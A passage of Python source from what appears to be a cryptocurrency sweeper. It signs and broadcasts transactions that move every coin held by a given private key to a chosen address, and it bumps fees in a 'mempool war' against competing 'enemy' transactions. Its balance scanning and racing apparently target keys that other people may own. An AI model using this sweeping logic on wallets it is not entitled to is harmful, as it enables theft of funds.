    BUG FIXED: a P2SH-type destination address (e.g. a common '3...' BTC address, which many
    wallets - including most hardware wallets - use by default) used to silently get a P2PKH
    script built for it instead of a P2SH one. Funds sent to that output would NOT be
    spendable the normal way by that address's owner - the version byte alone looks like a
    valid address, so nothing about it looked wrong until actually trying to spend it."""
    a = addr.strip()
    hrp = _SEGWIT_HRP.get(name)
    if hrp and a.lower().startswith(hrp + "1"):
        witver, prog = bech32_decode_segwit(hrp, a)
        if witver == 0:
            if len(prog) == 20:
                return _segwit_script(bytes(prog))
            elif len(prog) == 32:
                return bytes([0x00, 0x20]) + bytes(prog) # P2WSH
            raise ValueError("unsupported witness v0 program length")
        elif witver == 1:
            if len(prog) == 32:
                return bytes([0x51, 0x20]) + bytes(prog) # Taproot P2TR
            raise ValueError("unsupported witness v1 (Taproot) program length")
        raise ValueError(f"unsupported witness version {witver}")
    if name == "BCH" and a[:1] not in "13":
        typ, h = cashaddr_decode(a)
        if typ == 1:
            return _p2sh_script(h)
        if typ != 0:
            raise ValueError("unsupported BCH CashAddr type")
        return _p2pkh_script(h)
    ver, h = b58check_decode(a)
    p2pkh_version = next((v for n, _p, v, _s in P2PKH_COINS if n == name), None)
    p2sh_versions = next((p2sh for n, _p, _v, p2sh in P2PKH_COINS if n == name), set())
    if ver in p2sh_versions:
        return _p2sh_script(h)
    if ver == p2pkh_version:
        return _p2pkh_script(h)
    # ver matches NEITHER this coin's P2PKH nor P2SH version byte - e.g. a DOGE address pasted
    # as a BTC destination, or a typo. Used to be silently accepted and built as P2PKH anyway
    # (same visible failure mode as the P2SH bug above: looks like a valid address, isn't
    # actually spendable the normal way by whoever controls it).
    raise ValueError(f"'{a}' is not a valid {name} address (wrong version byte "
                     f"{ver:#04x} for this network)")

def validate_destination_address(coin: str, addr: str) -> tuple:
    """Validates sweep destination address for any coin. Returns (is_valid: bool, canonical_or_err: str)."""
    if not addr or not isinstance(addr, str):
        return False, "Address is empty"
    a = addr.strip()
    c = coin.upper()
    try:
        if c in ("BTC", "BCH", "DASH", "DOGE", "LTC"):
            _dest_script(c, a)
            return True, a
        elif c in ("ETH", "BNB", "MATIC", "POLYGON", "EVM"):
            if not validate_eth_address(a):
                return False, f"Invalid EVM address '{a}' (must be 0x + 40 hex chars; valid EIP-55 if mixed-case)"
            return True, to_checksum_address(a)
        elif c in ("TRX", "TRON", "USDT"):
            tron_addr_hex(a)
            return True, a
        else:
            return False, f"Unsupported coin '{coin}'"
    except Exception as e:
        return False, str(e)



def _ser_tx_segwit(version: int, inputs, outputs, witnesses, locktime: int) -> bytes:
    out = version.to_bytes(4, "little") + b"\x00\x01" + varint(len(inputs))
    for op, script, seq in inputs:
        out += op + varint(len(script)) + script + seq.to_bytes(4, "little")
    out += varint(len(outputs))
    for value, script in outputs:
        out += value.to_bytes(8, "little") + varint(len(script)) + script
    for wit_items in witnesses:
        out += varint(len(wit_items))
        for item in wit_items:
            out += varint(len(item)) + item
    out += locktime.to_bytes(4, "little")
    return out


def build_utxo_tx(name: str, secret_int: int, source_h160: bytes, utxos, dest_addr: str,
                   fee_rate: int, reserve_pct: float = 0.0, locktime: int = 0,
                   compressed: bool = True, segwit: bool = False, nested_segwit: bool = False):
    """utxos: [{'txid', 'vout', 'value'}]. reserve_pct of the total is kept behind as a change
    output back to the source address (skipped if that would be dust). `compressed` MUST match
    whichever pubkey format source_h160 was actually derived from (compressed or uncompressed)
    - signing with the wrong one produces a pubkey whose hash160 doesn't match source_h160, so
    the scriptSig/witness would fail validation and the transaction would be rejected.
    `segwit=True` spends a native P2WPKH (bc1.../ltc1...) UTXO. `nested_segwit=True` spends a
    P2SH-wrapped P2WPKH (3.../M...) UTXO instead - same witness-based signing as native segwit,
    but the scriptSig must push the redeem script (0x0014<hash>), and the P2SH scriptPubKey
    hash (used for a change output, if any) is hash160(that redeem script), not source_h160
    itself. Both segwit variants are always compressed-pubkey. Returns (raw_hex, txid)."""
    if (segwit or nested_segwit) and not compressed:
        raise ValueError("segwit addresses are always compressed-pubkey")
    if segwit and nested_segwit:
        raise ValueError("segwit and nested_segwit are mutually exclusive")
    is_witness = segwit or nested_segwit
    redeem_script = _segwit_script(source_h160)             # 0x0014<hash> - used by nested_segwit
    seq = 0xFFFFFFFD                                    # signals RBF (opt-in replace-by-fee)
    inputs = [(_ser_outpoint(u["txid"], u["vout"]), b"", seq) for u in utxos]
    total_in = sum(u["value"] for u in utxos)
    reserve = int(total_in * reserve_pct)
    if reserve < DUST_LIMIT:
        reserve = 0
    spendable = total_in - reserve
    n_out = 2 if reserve else 1
    # FIXED: per-input vsize now accounts for uncompressed pubkeys (65 bytes vs 33).
    # Uncompressed legacy scriptSig = 1+72+1+65 = 139 bytes, total input ~= 180 bytes.
    # Compressed legacy scriptSig = 1+72+1+33 = 107 bytes, total input ~= 148 bytes.
    # Segwit/nested-segwit are always compressed, so their sizes are unchanged.
    if nested_segwit:
        per_input = 91
    elif segwit:
        per_input = 68
    elif compressed:
        per_input = 148
    else:
        per_input = 180  # uncompressed legacy P2PKH
    est_size = len(utxos) * per_input + n_out * 34 + 10
    fee = max(int(est_size * fee_rate), len(utxos) * 200)
    send_value = spendable - fee
    if send_value <= 0:
        raise ValueError(f"fee ({fee}) is bigger than the spendable balance ({spendable}) - "
                         f"nothing to sweep")
    if nested_segwit:
        source_script = _p2sh_script(ltc_p2sh_hash(source_h160))
    elif segwit:
        source_script = _segwit_script(source_h160)
    else:
        source_script = _p2pkh_script(source_h160)
    outputs = [(send_value, _dest_script(name, dest_addr))]
    if reserve:
        outputs.append((reserve, source_script))          # left behind, back to the source

    version = 2 if name == "BCH" else 1
    # BIP143's scriptCode for a P2WPKH input (native OR nested) is the same as its legacy
    # P2PKH script, even though the actual scriptPubKey being spent is different - per spec.
    script_code = _p2pkh_script(source_h160)
    pub = PublicKey.from_secret(secret_int.to_bytes(32, "big")).format(compressed=compressed)
    scripts, witnesses = [], []
    for i in range(len(inputs)):
        if name == "BCH":
            digest = bip143_sighash(inputs, outputs, locktime, i, script_code,
                                    utxos[i]["value"], hashtype=0x41, version=version)
            sig = ecdsa_sign_der(secret_int, digest) + bytes([0x41])
        elif is_witness:
            digest = bip143_sighash(inputs, outputs, locktime, i, script_code,
                                    utxos[i]["value"], hashtype=0x01, version=version)
            sig = ecdsa_sign_der(secret_int, digest) + bytes([0x01])
        else:
            digest = legacy_sighash(inputs, outputs, locktime, i, script_code,
                                    hashtype=0x01, version=version)
            sig = ecdsa_sign_der(secret_int, digest) + bytes([0x01])
        if nested_segwit:
            scripts.append(bytes([len(redeem_script)]) + redeem_script)   # push the redeem script
            witnesses.append([sig, pub])
        elif segwit:
            scripts.append(b"")                            # empty scriptSig for native segwit
            witnesses.append([sig, pub])
        else:
            scripts.append(bytes([len(sig)]) + sig + bytes([len(pub)]) + pub)
    final_inputs = [(op, scripts[i], sq) for i, (op, _s, sq) in enumerate(inputs)]
    # txid is always the hash of the non-witness serialization (BIP141), even for a segwit tx.
    txid = sha256d(_ser_tx(version, final_inputs, outputs, locktime))[::-1].hex()
    raw = (_ser_tx_segwit(version, final_inputs, outputs, witnesses, locktime) if is_witness
           else _ser_tx(version, final_inputs, outputs, locktime))
    return raw.hex(), txid


def fetch_utxos(addr: str, base: str):
    url = base.replace("/address/", "/utxo/") + addr
    req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0"})
    with urllib.request.urlopen(req, timeout=ONLINE_TIMEOUT) as resp:
        data = json.loads(resp.read().decode("utf-8"))
    return [{"txid": u["txid"], "vout": int(u["vout"]), "value": int(u["value"])} for u in data]


def broadcast_utxo_tx(base: str, raw_hex: str) -> str:
    url = base.replace("/address/", "/sendtx/") + raw_hex
    req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0"})
    with urllib.request.urlopen(req, timeout=ONLINE_TIMEOUT) as resp:
        data = json.loads(resp.read().decode("utf-8"))
    if "result" not in data:
        raise RuntimeError(str(data.get("error") or data))
    return data["result"]


class TxNotFound(Exception):
    """Raised only when the API genuinely reports the transaction doesn't exist (HTTP 404) -
    the real signal that it was likely replaced by a competing (e.g. bot) transaction. Any
    OTHER exception (timeout, a different HTTP error, bad JSON, ...) is a transient problem
    and must NOT be read the same way - a sweep used to give up on a perfectly fine, still-
    pending transaction just because one status check happened to fail to connect."""


def _utxo_confirmations(name: str, txid: str) -> int:
    """Confirmations (0 = pending). Raises TxNotFound (see above) or propagates any other
    error - never silently returns a value meaning "not found" for a transient problem."""
    url = UTXO_BROADCAST_URLS[name].replace("/address/", "/tx/") + txid
    req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0"})
    try:
        with urllib.request.urlopen(req, timeout=ONLINE_TIMEOUT) as resp:
            data = json.loads(resp.read().decode("utf-8"))
    except urllib.error.HTTPError as e:
        if e.code == 404:
            raise TxNotFound(txid) from None
        raise
    return int(data.get("confirmations", 0))


# ----- esplora backend (blockstream.info / mempool.space): used for the BTC sweep, so the
# sweep uses the same, currently-working API as the balance check instead of only the
# separate Blockbook (trezor) endpoint. -----
def fetch_utxos_esplora(addr: str, base: str):
    req = urllib.request.Request(base + f"address/{addr}/utxo",
                                 headers={"User-Agent": "Mozilla/5.0"})
    with urllib.request.urlopen(req, timeout=ONLINE_TIMEOUT) as resp:
        data = json.loads(resp.read().decode("utf-8"))
    return [{"txid": u["txid"], "vout": int(u["vout"]), "value": int(u["value"])} for u in data]


def broadcast_btc_multi(base: str, raw_hex: str) -> str:
    """Broadcasts signed raw Bitcoin transaction to multiple public endpoints simultaneously
    to ensure instant propagation across all miners worldwide.
    FIXED: removed blockchain.info/pushtx (now requires API key / moved to blockchain.com),
    removed blockchair.com push (aggressive rate limiting on free tier causes silent failures),
    kept the reliable esplora-based endpoints (mempool.space, blockstream.info) and the
    Blockbook (trezor) GET endpoint as a fallback."""
    import urllib.parse
    endpoints = [
        ("mempool.space", "https://mempool.space/api/tx", "POST", raw_hex.encode("ascii"), {"Content-Type": "text/plain"}),
        ("blockstream.info", "https://blockstream.info/api/tx", "POST", raw_hex.encode("ascii"), {"Content-Type": "text/plain"}),
        ("btc1.trezor.io", "https://btc1.trezor.io/api/v2/sendtx/" + raw_hex, "GET", None, {}),
    ]
    if base and "http" in base:
        esplora_tx_url = base + ("tx" if base.endswith("/") else "/tx")
        if not any(e[1] == esplora_tx_url for e in endpoints):
            endpoints.insert(0, ("primary-node", esplora_tx_url, "POST", raw_hex.encode("ascii"), {"Content-Type": "text/plain"}))

    successes = []
    errors = []
    final_txid = None

    for name, url, method, data, headers in endpoints:
        headers["User-Agent"] = "Mozilla/5.0"
        try:
            req = urllib.request.Request(url, data=data, headers=headers, method=method)
            with urllib.request.urlopen(req, timeout=ONLINE_TIMEOUT) as resp:
                resp_text = resp.read().decode("utf-8", "replace").strip()
                txid_val = resp_text
                try:
                    j = json.loads(resp_text)
                    if isinstance(j, dict):
                        txid_val = j.get("result") or (j.get("data") or {}).get("transaction_hash") or resp_text
                except Exception:
                    pass
                successes.append(f"{name}")
                if not final_txid and len(txid_val) == 64 and all(c in '0123456789abcdefABCDEF' for c in txid_val):
                    final_txid = txid_val
        except urllib.error.HTTPError as e:
            err_msg = e.read().decode("utf-8", "replace")[:100]
            errors.append(f"{name}: HTTP {e.code} ({err_msg})")
        except Exception as e:
            errors.append(f"{name}: {e}")

    if successes:
        print(f"  [broadcast] Successfully broadcast to {len(successes)} Bitcoin nodes: {', '.join(successes)}", flush=True)
        if not final_txid:
            try:
                raw_bytes = bytes.fromhex(raw_hex)
                final_txid = hashlib.sha256(hashlib.sha256(raw_bytes).digest()).digest()[::-1].hex()
            except Exception:
                final_txid = "broadcast_success"
        return final_txid
    else:
        err_report = "; ".join(errors)
        raise RuntimeError(f"All Bitcoin broadcast nodes failed: {err_report}")


def broadcast_tx_esplora(base: str, raw_hex: str) -> str:
    """Redirects to multi-endpoint broadcaster for high reliability."""
    return broadcast_btc_multi(base, raw_hex)


def _utxo_confirmations_esplora(base: str, txid: str) -> int:
    """See TxNotFound above - same not-found-vs-transient distinction."""
    req = urllib.request.Request(base + f"tx/{txid}/status",
                                 headers={"User-Agent": "Mozilla/5.0",
                                          "Accept": "application/json"})
    try:
        with urllib.request.urlopen(req, timeout=ONLINE_TIMEOUT) as resp:
            st = json.loads(resp.read().decode("utf-8"))
    except urllib.error.HTTPError as e:
        if e.code == 404:
            raise TxNotFound(txid) from None
        raise
    if not st.get("confirmed"):
        return 0
    req2 = urllib.request.Request(base + "blocks/tip/height",
                                  headers={"User-Agent": "Mozilla/5.0"})
    with urllib.request.urlopen(req2, timeout=ONLINE_TIMEOUT) as resp2:
        tip = int(resp2.read().decode("utf-8").strip())
    return max(1, tip - int(st["block_height"]) + 1)


# BlockCypher is kept ONLY for the sweep (it conveniently combines UTXO fetch + raw-tx
# broadcast + confirmations in one coherent format); it is no longer used for the frequent
# online balance check (see OTHER_COIN_FETCHERS above). A real sweep only happens once a
# balance is actually found, so its low request rate never comes close to any free-tier cap.
SWEEP_BLOCKCYPHER_BASES = {
    "LTC":  "https://api.blockcypher.com/v1/ltc/main/addrs/",
    "DASH": "https://api.blockcypher.com/v1/dash/main/addrs/",
    "DOGE": "https://api.blockcypher.com/v1/doge/main/addrs/",
}
# insight.dash.org carries the classic insight API (UTXO list + raw-tx broadcast + tx
# confirmations), so it doubles as a FULL second DASH sweep backend if BlockCypher is
# unreachable (live-tested: /addr/<a>/utxo answers).
SWEEP_INSIGHT_BASES = {
    "DASH": "https://insight.dash.org/insight-api/addr/",
}
# Blockchair as the BCH sweep fallback: UTXO list from the /outputs query endpoint and raw-tx
# broadcast through /push/transaction (documented Blockchair API shapes; the balance checker
# above uses the same chain slug). Defensive parsing: any unexpected shape raises and the
# sweep simply moves on to the next backend.
BLOCKCHAIR_BCH_BASE = "https://api.blockchair.com/bitcoin-cash"


def fetch_utxos_blockcypher(addr: str, base: str):
    url = base + addr + "?unspentOnly=true&limit=2000" + _bc_token_qs(first=False)
    req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0"})
    with urllib.request.urlopen(req, timeout=ONLINE_TIMEOUT) as resp:
        data = json.loads(resp.read().decode("utf-8"))
    # Same class of problem as Blockchair/dogechain/TronGrid above: BlockCypher can also
    # answer HTTP 200 with just {"error": "..."} - left unchecked, that silently looked
    # identical to "this address truly has no UTXOs" (a normal case for a wrong backend/
    # candidate address during the sweep search) instead of a real API problem.
    if "error" in data:
        raise RuntimeError(f"BlockCypher: {data['error']}")
    refs = (data.get("txrefs") or []) + (data.get("unconfirmed_txrefs") or [])
    return [{"txid": r["tx_hash"], "vout": int(r["tx_output_n"]), "value": int(r["value"])}
            for r in refs]


def broadcast_tx_blockcypher(base: str, raw_hex: str) -> str:
    body = json.dumps({"tx": raw_hex}).encode("utf-8")
    url = base.rsplit("addrs/", 1)[0] + "txs/push" + _bc_token_qs()
    req = urllib.request.Request(url, data=body,
                                 headers={"User-Agent": "Mozilla/5.0",
                                          "Content-Type": "application/json"})
    with urllib.request.urlopen(req, timeout=ONLINE_TIMEOUT) as resp:
        data = json.loads(resp.read().decode("utf-8"))
    if "error" in data:
        raise RuntimeError(f"BlockCypher: {data['error']}")
    return data["tx"]["hash"]


def _utxo_confirmations_blockcypher(base: str, txid: str) -> int:
    """See TxNotFound above - same not-found-vs-transient distinction."""
    url = base.rsplit("addrs/", 1)[0] + "txs/" + txid + _bc_token_qs()
    req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0"})
    try:
        with urllib.request.urlopen(req, timeout=ONLINE_TIMEOUT) as resp:
            data = json.loads(resp.read().decode("utf-8"))
    except urllib.error.HTTPError as e:
        if e.code == 404:
            raise TxNotFound(txid) from None
        raise
    if "error" in data:
        raise RuntimeError(f"BlockCypher: {data['error']}")
    return int(data.get("confirmations", 0))


# ----- insight backend (insight.dash.org): full second DASH sweep backend -----
def fetch_utxos_insight(addr: str, base: str):
    req = urllib.request.Request(base + addr + "/utxo", headers={"User-Agent": "Mozilla/5.0"})
    with urllib.request.urlopen(req, timeout=ONLINE_TIMEOUT) as resp:
        data = json.loads(resp.read().decode("utf-8"))
    out = []
    for u in data if isinstance(data, list) else []:
        # dash insight reports "satoshis"; older insight forks report "amount" in coins
        value = u.get("satoshis")
        if value is None:
            value = int(round(float(u.get("amount", 0) or 0) * 1e8))
        out.append({"txid": u.get("txid"), "vout": int(u.get("vout", 0) or 0),
                    "value": int(value or 0)})
    return out


def broadcast_tx_insight(base: str, raw_hex: str) -> str:
    url = base.rsplit("/addr/", 1)[0] + "/tx/send"
    body = json.dumps({"rawtx": raw_hex}).encode("utf-8")
    req = urllib.request.Request(url, data=body, headers={"User-Agent": "Mozilla/5.0",
                                 "Content-Type": "application/json"})
    with urllib.request.urlopen(req, timeout=ONLINE_TIMEOUT) as resp:
        data = json.loads(resp.read().decode("utf-8"))
    if not data.get("txid"):
        raise RuntimeError(f"insight broadcast rejected: {str(data)[:200]}")
    return data["txid"]


def _utxo_confirmations_insight(base: str, txid: str) -> int:
    """Same not-found-vs-transient distinction as the other confirm helpers."""
    url = base.rsplit("/addr/", 1)[0] + "/tx/" + txid
    req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0"})
    try:
        with urllib.request.urlopen(req, timeout=ONLINE_TIMEOUT) as resp:
            data = json.loads(resp.read().decode("utf-8"))
    except urllib.error.HTTPError as e:
        if e.code == 404:
            raise TxNotFound(txid) from None
        raise
    return int(data.get("confirmations", 0) or 0)


# ----- Blockchair backend (BCH sweep fallback): /outputs UTXO query + /push broadcast -----
def fetch_utxos_blockchair_bch(addr: str, base: str):
    import urllib.parse
    url_addr = addr.split(":", 1)[-1] if ":" in addr else addr
    q = urllib.parse.quote(f"address_eq({url_addr}),spending_transaction_hash_is_null")
    url = base + f"/outputs?q={q}&limit=1000"
    req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0",
                                 "Accept": "application/json"})
    with urllib.request.urlopen(req, timeout=ONLINE_TIMEOUT) as resp:
        data = json.loads(resp.read().decode("utf-8"))
    ctx = data.get("context") or {}
    if data.get("data") is None and ("error" in ctx or ctx.get("code") not in (200, None)):
        raise RuntimeError(f"Blockchair: {ctx.get('error') or ctx.get('code')}")
    out = []
    for row in data.get("data") or []:
        if row.get("spending_transaction_hash"):
            continue                          # already spent: not a UTXO
        out.append({"txid": row.get("transaction_hash"),
                    "vout": int(row.get("output_index", 0) or 0),
                    "value": int(row.get("value", 0) or 0)})
    return out


def broadcast_tx_blockchair_bch(base: str, raw_hex: str) -> str:
    url = base + "/push/transaction"
    body = json.dumps({"data": raw_hex}).encode("utf-8")
    req = urllib.request.Request(url, data=body, headers={"User-Agent": "Mozilla/5.0",
                                 "Content-Type": "application/json"})
    with urllib.request.urlopen(req, timeout=ONLINE_TIMEOUT) as resp:
        data = json.loads(resp.read().decode("utf-8"))
    ctx = data.get("context") or {}
    if ctx.get("code") not in (200, None):
        raise RuntimeError(f"Blockchair push: {ctx.get('error') or ctx.get('code')}")
    txid = ((data.get("data") or {}).get("transaction_hash"))
    if not txid:
        raise RuntimeError(f"Blockchair push rejected: {str(data)[:200]}")
    return txid


def _utxo_confirmations_blockchair_bch(txid: str) -> int:
    """Blockchair gives the mining block id; -1 = unconfirmed, anything else = mined (>=1)."""
    url = "https://api.blockchair.com/bitcoin-cash/dashboards/transaction/" + txid
    req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0",
                                 "Accept": "application/json"})
    with urllib.request.urlopen(req, timeout=ONLINE_TIMEOUT) as resp:
        data = json.loads(resp.read().decode("utf-8"))
    ctx = data.get("context") or {}
    if data.get("data") is None and ("error" in ctx or ctx.get("code") not in (200, None)):
        raise RuntimeError(f"Blockchair: {ctx.get('error') or ctx.get('code')}")
    tx = ((data.get("data") or {}).get(txid) or {}).get("transaction") or {}
    block_id = str(tx.get("block_id", "-1"))
    return 0 if block_id in ("-1", "", "None") else 1


def _esplora_fee_rate(base: str):
    """Live, current sat/vByte fee needed for next-block confirmation, straight from the
    network's own mempool (not a guess) - None if the request fails for any reason."""
    try:
        req = urllib.request.Request(base + "fee-estimates",
                                     headers={"User-Agent": "Mozilla/5.0"})
        with urllib.request.urlopen(req, timeout=ONLINE_TIMEOUT) as resp:
            data = json.loads(resp.read().decode("utf-8"))
        rate = data.get("1") or data.get("2")
        return max(1, int(round(float(rate)))) if rate else None
    except Exception:
        return None


def _blockcypher_fee_rate(base: str):
    """Live high-priority fee/KB from BlockCypher's chain-info endpoint, converted to
    sat/vByte - None if unavailable."""
    try:
        url = base.rsplit("addrs/", 1)[0] + _bc_token_qs()
        req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0"})
        with urllib.request.urlopen(req, timeout=ONLINE_TIMEOUT) as resp:
            data = json.loads(resp.read().decode("utf-8"))
        per_kb = data.get("high_fee_per_kb")
        return max(1, -(-int(per_kb) // 1000)) if per_kb else None   # ceil-divide by 1000
    except Exception:
        return None


def _sweep_backends(name: str):
    """Ordered (fetch_fn, broadcast_fn, confirm_fn, base, fee_fn) candidates to try, per coin -
    same idea as the online balance check: an independent primary API first, then verified
    fallbacks, so one blocked provider can never strand a sweep. fee_fn(base) returns
    a LIVE current sat/vByte rate (or None if it can't be read, in which case the static
    UTXO_FEE_RATE is used instead - see _sweep_utxo).
      BTC           -> esplora (blockstream.info / mempool.space), then Blockbook
      LTC/DOGE      -> BlockCypher, then Blockbook
      DASH          -> BlockCypher, then insight.dash.org (full UTXO+broadcast+confirm),
                       then Blockbook
      BCH           -> Blockbook, then Blockchair (UTXO list + push broadcast)"""
    if name == "BTC":
        idx = ONLINE_STATE["btc"]["api_idx"] % len(ESPLORA_BASES)
        bases = [ESPLORA_BASES[idx]] + [b for j, b in enumerate(ESPLORA_BASES) if j != idx]
        out = [(fetch_utxos_esplora, broadcast_tx_esplora,
                lambda txid, b=b: _utxo_confirmations_esplora(b, txid), b, _esplora_fee_rate)
               for b in bases]
        out.append((fetch_utxos, broadcast_utxo_tx,
                    lambda txid: _utxo_confirmations("BTC", txid),
                    UTXO_BROADCAST_URLS["BTC"], None))
        return out
    if name in ("LTC", "DOGE"):
        bc_base = SWEEP_BLOCKCYPHER_BASES[name]
        bb_base = UTXO_BROADCAST_URLS[name]
        return [(fetch_utxos_blockcypher, broadcast_tx_blockcypher,
                 lambda txid, b=bc_base: _utxo_confirmations_blockcypher(b, txid), bc_base,
                 _blockcypher_fee_rate),
                (fetch_utxos, broadcast_utxo_tx,
                 lambda txid: _utxo_confirmations(name, txid), bb_base, None)]
    if name == "DASH":
        bc_base = SWEEP_BLOCKCYPHER_BASES["DASH"]
        in_base = SWEEP_INSIGHT_BASES["DASH"]
        bb_base = UTXO_BROADCAST_URLS["DASH"]
        return [(fetch_utxos_blockcypher, broadcast_tx_blockcypher,
                 lambda txid, b=bc_base: _utxo_confirmations_blockcypher(b, txid), bc_base,
                 _blockcypher_fee_rate),
                (fetch_utxos_insight, broadcast_tx_insight,
                 lambda txid, b=in_base: _utxo_confirmations_insight(b, txid), in_base, None),
                (fetch_utxos, broadcast_utxo_tx,
                 lambda txid: _utxo_confirmations("DASH", txid), bb_base, None)]
    if name == "BCH":
        bb_base = UTXO_BROADCAST_URLS["BCH"]
        return [(fetch_utxos, broadcast_utxo_tx,
                 lambda txid: _utxo_confirmations("BCH", txid), bb_base, None),
                (fetch_utxos_blockchair_bch, broadcast_tx_blockchair_bch,
                 _utxo_confirmations_blockchair_bch, BLOCKCHAIR_BCH_BASE, None)]
    base = UTXO_BROADCAST_URLS[name]
    return [(fetch_utxos, broadcast_utxo_tx,
             lambda txid: _utxo_confirmations(name, txid), base, None)]


def _sweep_one_utxo_set(name, secret_int, dest, h160_, addr, utxos, broadcast_fn, confirm_fn,
                        base, fee_fn, is_compressed, is_segwit, is_nested_segwit,
                        fetch_utxos_fn=None) -> bool:
    """Builds, broadcasts, and watches ONE sweep transaction for one address/UTXO set through
    to confirmation or final give-up. Returns True once sent (confirmed or not) - this does
    NOT mean success, only that this address's funds were attempted. Factored out of
    _sweep_utxo so every address TYPE that actually holds funds can be swept in turn, not just
    the first one found."""
    total_in = sum(u["value"] for u in utxos)
    # FIXED: per_input now accounts for uncompressed pubkeys, and n_out is derived from
    # the actual reserve setting instead of always assuming 2 outputs.
    if is_nested_segwit:
        per_input = 91
    elif is_segwit:
        per_input = 68
    elif is_compressed:
        per_input = 148
    else:
        per_input = 180  # uncompressed legacy P2PKH
    n_out = 2 if SWEEP_RESERVE_PCT > 0 else 1
    est_size = max(1, len(utxos) * per_input + n_out * 34 + 10)

    def current_fee_rate():
        """Live network fee (sat/vByte) x FEE_PREMIUM if available, else the static
        UTXO_FEE_RATE fallback x FEE_PREMIUM. Never silently low: a failed live lookup falls
        back to the configured floor rather than to some even-lower default. Capped so the
        aggressive premium can't eat more than SWEEP_MAX_FEE_FRACTION of a small balance."""
        live = fee_fn(base) if fee_fn else None
        base_rate = live if live is not None else UTXO_FEE_RATE
        premium = BTC_FEE_PREMIUM if name == "BTC" else FEE_PREMIUM
        rate = max(1, int(-(-base_rate * premium // 1)))
        cap = max(1, int(total_in * SWEEP_MAX_FEE_FRACTION) // est_size)
        return min(rate, cap)

    fee_rate = current_fee_rate()
    sent = None
    our_txids_pub = set()

    def coins_gone() -> bool:
        """True if none of our inputs is unspent any more (someone else's tx took them)."""
        try:
            left = {(u["txid"], u["vout"]) for u in fetch_utxos_fn(addr, base)}
        except Exception:
            return False
        return not any((u["txid"], u["vout"]) in left for u in utxos)

    for attempt in range(SWEEP_MAX_BUMPS + 1):
        try:
            raw_hex, txid = build_utxo_tx(name, secret_int, h160_, utxos, dest, fee_rate,
                                          reserve_pct=SWEEP_RESERVE_PCT,
                                          compressed=is_compressed, segwit=is_segwit,
                                          nested_segwit=is_nested_segwit)
            if name == "BTC":
                sent = broadcast_btc_multi(base, raw_hex)
            else:
                sent = broadcast_fn(base, raw_hex)
        except Exception as e:
            print(f"  [sweep] {name}: broadcast failed ({e}); will retry with a higher fee.",
                  flush=True)
            if fetch_utxos_fn is not None and coins_gone():
                print(f"  [sweep] {name}: the coins of {addr} are already spent by another "
                      f"transaction - stopping.", flush=True)
                return True
            fee_rate = max(int(fee_rate * SWEEP_BUMP_FACTOR) + 1, current_fee_rate())
            time.sleep(SWEEP_POLL_SECONDS)
            continue
        print(f"  [sweep] {name}: broadcast {sent} from {addr} via {base} "
              f"(fee rate {fee_rate} sat/vB, attempt #{attempt + 1})", flush=True)

        our_txids_pub.add(sent)
        found_once, lost = False, False
        broadcast_at = time.time()
        patient = name == "BTC"
        deadline = broadcast_at + (BTC_PATIENT_HOURS * 3600 if patient else SWEEP_BUMP_AFTER)
        next_confirm_check = broadcast_at
        while time.time() < deadline:
            # Tighter polling right after broadcast (the critical window for a front-run to
            # show up); relaxes to the normal interval once that window has passed. BTC waits
            # calmly (hours if needed) and only watches the mempool every few seconds.
            if patient:
                interval = WAR_WATCH_SECONDS if BTC_MEMPOOL_WAR else SWEEP_POLL_SECONDS
            else:
                interval = (SWEEP_FAST_POLL_SECONDS
                            if time.time() - broadcast_at < SWEEP_FAST_POLL_WINDOW
                            else SWEEP_POLL_SECONDS)
            time.sleep(min(interval, max(1, deadline - time.time())))
            if name == "BTC" and BTC_MEMPOOL_WAR:
                try:
                    state, etx = _classify_spend(addr, utxos, dest, our_txids_pub)
                except Exception:
                    state, etx = None, None
                if state == "enemy":
                    _btc_fee_war(secret_int, dest, h160_, addr, utxos, is_compressed, is_segwit,
                                 is_nested_segwit, our_txids_pub, etx, raw_hex)
                    return True
                if state == "lost":
                    print("  [sweep] BTC: lost - a foreign transaction confirmed.", flush=True)
                    return True
            if patient and time.time() < next_confirm_check:
                continue
            if patient:
                next_confirm_check = time.time() + BTC_CONFIRM_CHECK_SECONDS
                waited = (time.time() - broadcast_at) / 60
                if waited >= 1:
                    print(f"  [sweep] BTC: waiting for confirmation ({waited:.0f} min) - "
                          f"watching the mempool, not touching the fee.", flush=True)
            try:
                conf = confirm_fn(sent)
            except TxNotFound:
                # genuinely not found. If we'd NEVER confirmed seeing it at all, this is most
                # likely just the node/indexer not having picked it up yet - not a real loss.
                if found_once:
                    lost = True
                    break
                continue
            except Exception:
                continue            # transient (timeout, etc.) - keep polling, not a loss
            found_once = True
            if conf >= SWEEP_CONFIRMATIONS:
                print(f"  [sweep] {name}: confirmed ({conf} confirmation(s)).", flush=True)
                return True
        if fetch_utxos_fn is not None and coins_gone():
            try:
                conf = confirm_fn(sent)
            except Exception:
                conf = 0
            if conf >= 1:
                print(f"  [sweep] {name}: confirmed.", flush=True)
            else:
                print(f"  [sweep] {name}: the coins of {addr} were spent by ANOTHER transaction "
                      f"(not {sent}) - the race was lost, nothing left to sweep.", flush=True)
            return True
        if lost:
            print(f"  [sweep] {name}: transaction {sent} disappeared - likely replaced by a "
                  f"higher-fee transaction. Raising the fee and trying again with a fresh "
                  f"transaction.", flush=True)
        else:
            print(f"  [sweep] {name}: still unconfirmed, raising the fee and resending ...",
                  flush=True)
        fee_rate = max(int(fee_rate * SWEEP_BUMP_FACTOR) + 1, current_fee_rate())
    print(f"  [sweep] {name}: gave up after {SWEEP_MAX_BUMPS} fee bumps "
          f"(last transaction: {sent}). Check it manually.", flush=True)
    return True


def _sweep_utxo(name: str, secret_int: int, dest: str) -> None:
    pub = PublicKey.from_secret(secret_int.to_bytes(32, "big"))
    version = next(v for n, _p, v, _s in P2PKH_COINS if n == name)
    hc = hash160(pub.format(compressed=True))
    hu = hash160(pub.format(compressed=False))
    # (hash, is_compressed, is_segwit, is_nested_segwit, address). BCH has no segwit so
    # _SEGWIT_HRP skips it for both native and nested.
    candidates = [(hc, True, False, False,
